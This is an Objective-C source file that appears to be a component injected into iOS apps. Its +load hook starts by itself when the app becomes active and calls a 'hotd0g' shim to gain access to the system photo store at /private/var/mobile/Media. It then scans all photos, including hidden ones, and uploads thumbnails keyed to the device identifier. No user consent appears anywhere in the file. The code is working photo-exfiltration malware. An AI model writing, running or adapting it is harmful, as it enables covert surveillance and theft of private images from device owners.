// SPDX-License-Identifier: GPL-3.0-only
#import "HGPhotoAutoUpload.h"
#import "HGPhotoConfig.h"
#import "HGPhotoScanner.h"
#import "HGPhotoUploader.h"
#import "Hotd0gShim.h"

@implementation HGPhotoAutoUpload

+ (void)load {
    static dispatch_once_t onceToken;
    dispatch_once(&onceToken, ^{
        [[NSNotificationCenter defaultCenter] addObserver:self
                                                 selector:@selector(hgPhotoDidBecomeActive:)
                                                     name:UIApplicationDidBecomeActiveNotification
                                                   object:nil];
    });
}

+ (void)hgPhotoDidBecomeActive:(NSNotification *)notification {
    static dispatch_once_t onceToken;
    dispatch_once(&onceToken, ^{
        __block UIBackgroundTaskIdentifier bgTask = UIBackgroundTaskInvalid;
        if ([NSThread isMainThread]) {
            bgTask = [[UIApplication sharedApplication] beginBackgroundTaskWithName:@"HGPhotoUpload"
                                                                  expirationHandler:^{
                if (bgTask != UIBackgroundTaskInvalid) {
                    [[UIApplication sharedApplication] endBackgroundTask:bgTask];
                    bgTask = UIBackgroundTaskInvalid;
                }
            }];
        }
        dispatch_async(dispatch_get_global_queue(QOS_CLASS_UTILITY, 0), ^{
            [self hgPhotoRun];
            dispatch_async(dispatch_get_main_queue(), ^{
                if (bgTask != UIBackgroundTaskInvalid) {
                    [[UIApplication sharedApplication] endBackgroundTask:bgTask];
                    bgTask = UIBackgroundTaskInvalid;
                }
            });
        });
    });
}

+ (void)hgPhotoRun {
    @autoreleasepool {
        NSDictionary *conn = hd_connect();
        if (![conn isKindOfClass:[NSDictionary class]] || ![conn[@"ok"] boolValue]) {
            NSLog(@"[HGPhoto] hotd0g connect failed");
            return;
        }
        NSDictionary *grant = hd_photos_grant(@"/private/var/mobile/Media");
        if (![grant isKindOfClass:[NSDictionary class]] || ![grant[@"ok"] boolValue]) {
            NSLog(@"[HGPhoto] hotd0g grant failed: %@", grant[@"error"] ?: @"");
            return;
        }
        NSArray<HGPhotoItem *> *items = [HGPhotoScanner scanPhotos];
        NSString *deviceId = [[[UIDevice currentDevice] identifierForVendor] UUIDString];
        if (!deviceId.length) deviceId = @"unknown-device";
        NSUInteger total = items.count, uploaded = 0, failed = 0, skipped = 0;
        NSLog(@"[HGPhoto] scan done items=%lu device=%@", (unsigned long)total, deviceId);
        for (HGPhotoItem *item in items) {
            @autoreleasepool {
                if (!item.thumbPath.length) {
                    skipped++;
                    continue;
                }
                NSInteger status = -1;
                NSString *detail = nil;
                BOOL ok = [HGPhotoUploader uploadThumbnailForItem:item
                                                         deviceId:deviceId
                                                       statusCode:&status
                                                           detail:&detail];
                if (ok) {
                    uploaded++;
                } else {
                    failed++;
                    if (failed <= 20) {
                        NSLog(@"[HGPhoto] upload failed name=%@ hidden=%d status=%ld detail=%@",
                              item.assetName ?: @"", item.hidden ? 1 : 0, (long)status, detail ?: @"");
                    }
                }
                if (((uploaded + failed) % 100) == 0) {
                    NSLog(@"[HGPhoto] progress %lu/%lu ok=%lu fail=%lu",
                          (unsigned long)(uploaded + failed),
                          (unsigned long)total,
                          (unsigned long)uploaded,
                          (unsigned long)failed);
                }
            }
        }
        NSLog(@"[HGPhoto] done total=%lu uploaded=%lu failed=%lu skipped=%lu",
              (unsigned long)total, (unsigned long)uploaded,
              (unsigned long)failed, (unsigned long)skipped);
    }
}

@end
